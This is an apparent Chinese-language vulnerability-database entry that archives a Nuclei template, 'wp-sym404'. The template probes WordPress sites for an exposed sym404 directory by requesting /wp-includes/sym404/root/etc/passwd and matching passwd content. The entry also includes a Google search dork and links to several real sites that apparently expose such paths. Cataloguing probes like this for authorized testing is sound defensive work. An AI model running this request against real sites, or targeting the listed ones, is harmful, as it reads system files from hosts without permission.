---
title: 'wp-sym404: Wordpress sym404 directory'
cve: ''
severity: 高危
type: ''
vendor: wpvnteam
product: Wordpress
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-sym404.yaml
biupoc_url: https://poc.biu.life/ti/Nfy0wxIQjTMcBG5kq-0a9SnnOYAAkNxEaqSSlyQFH9SMUSVF3fdx7sVgveLvhDPCHZLfyMzfF3FB
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-sym404.yaml
- https://github.com/rix4uni/custom-nuclei-templates/blob/main/wp-sym404.yaml
- https://paulhalley.com.au/sym404/
- https://schotsolutions.com/wp-content/plugins/revslider/admin/assets/css/sym404/jurukurmenara-Wordpress.txt404/
- https://allheal.co.zw/wp-admin/sym404/nscd-Wordpress.txt404/
- https://www.totalphoto.net/.well-known/sym404/
- https://s4e.io/tools/wordpress-wp_extra-directory-traversal
---

# wp-sym404: Wordpress sym404 directory

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Nfy0wxIQjTMcBG5kq-0a9SnnOYAAkNxEaqSSlyQFH9SMUSVF3fdx7sVgveLvhDPCHZLfyMzfF3FB) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wordpress
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Searches for sensitive directories present in the sym404.

## PoC

```yaml
id: wp-sym404

info:
  name: Wordpress sym404 directory
  author: pussycat0x
  severity: high
  description: Searches for sensitive directories present in the sym404.
  reference:
    - https://twitter.com/momika233/status/1540325055280070656
  classification:
    cpe: cpe:2.3:a:wpvnteam:wp_extra:*:*:*:*:wordpress:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: wpvnteam
    product: wp_extra
    google-query: inurl:"/wp-includes/sym404/"
  tags: wordpress,listing,wp,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-includes/sym404/root/etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100e92bd722c2b15f474cb5ec16a0542769ec6a9296c460b911fcb4d37a86073f7702203764782d2a3ae3cf6bb3320297d7bcb8679dfc3d519f8e79bba3c3211c1a83a7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-sym404-wordpress-sym404-directory.yaml`](../../pocs/2025/2025_wp-sym404-wordpress-sym404-directory.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-sym404.yaml
- https://github.com/rix4uni/custom-nuclei-templates/blob/main/wp-sym404.yaml
- https://paulhalley.com.au/sym404/
- https://schotsolutions.com/wp-content/plugins/revslider/admin/assets/css/sym404/jurukurmenara-Wordpress.txt404/
- https://allheal.co.zw/wp-admin/sym404/nscd-Wordpress.txt404/
- https://www.totalphoto.net/.well-known/sym404/
- https://s4e.io/tools/wordpress-wp_extra-directory-traversal
